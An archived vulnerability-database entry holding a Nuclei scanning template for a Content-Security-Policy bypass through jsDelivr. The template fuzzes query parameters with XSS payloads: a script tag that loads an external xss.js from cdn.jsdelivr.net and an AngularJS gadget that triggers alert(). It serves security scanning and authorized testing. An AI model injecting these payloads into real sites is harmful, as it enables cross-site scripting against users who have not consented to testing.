---
title: 'jsdelivr-csp-bypass: Content-Security-Policy Bypass - jsDelivr'
cve: ''
severity: 中危
type: ''
vendor: ''
product: jsdelivr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/jsdelivr-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/EsEQZ7UoM_foOQNb4XsTsUAKuv5fj3ygjpvUOxp81j5a8x-4AkqKa8-R9Zm7tRzicJTI9aBKbGDaLJ6Gjn5OqtGkbGhG4hFbajC272GdxsU
references:
- https://www.jsdelivr.com/package/npm/csp-bypass
- https://cdn.jsdelivr.net/npm/csp-bypass/
- https://ian.nl/blog/bypass-csp-jsdelivr
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://www.youtube.com/watch?v=zl93j8WisA0
- https://ian.nl/payloads
- https://dev.to/pirateducky/csp-porfavor-aji
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
---

# jsdelivr-csp-bypass: Content-Security-Policy Bypass - jsDelivr

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EsEQZ7UoM_foOQNb4XsTsUAKuv5fj3ygjpvUOxp81j5a8x-4AkqKa8-R9Zm7tRzicJTI9aBKbGDaLJ6Gjn5OqtGkbGhG4hFbajC272GdxsU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：jsdelivr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: jsdelivr-csp-bypass

info:
  name: Content-Security-Policy Bypass - jsDelivr
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,jsdelivr,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "jsdelivr.net"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: jsdelivr_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://cdn.jsdelivr.net/gh/renniepak/xss/xss.js"></script>'
        - '<script src="https://cdn.jsdelivr.net/npm/angular@1.8.3/angular.min.js"></script><div ng-app><img src=x ng-on-error="window=$event.target.ownerDocument.defaultView;window.alert(window.origin);">'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "jsdelivr_csp_xss == true"
# digest: 490a00463044022030292f315804daa3716ea2da8bf33fb199314d0a3b2b9cd1b5b8a885ea17756b02201bcb779f916d56660b2e926aafff37985d31fbe5e8ff49f34a7b4a630af9c35b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jsdelivr-csp-bypass-content-security-policy-bypass-jsdelivr.yaml`](../../pocs/2025/2025_jsdelivr-csp-bypass-content-security-policy-bypass-jsdelivr.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/jsdelivr-csp-bypass.yaml
- https://www.jsdelivr.com/package/npm/csp-bypass
- https://cdn.jsdelivr.net/npm/csp-bypass/
- https://ian.nl/blog/bypass-csp-jsdelivr
- https://github.com/qazbnm456/awesome-security-trivia/blob/master/Ways-to-bypass-CSP.md
- https://www.youtube.com/watch?v=zl93j8WisA0
- https://ian.nl/payloads
- https://dev.to/pirateducky/csp-porfavor-aji
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
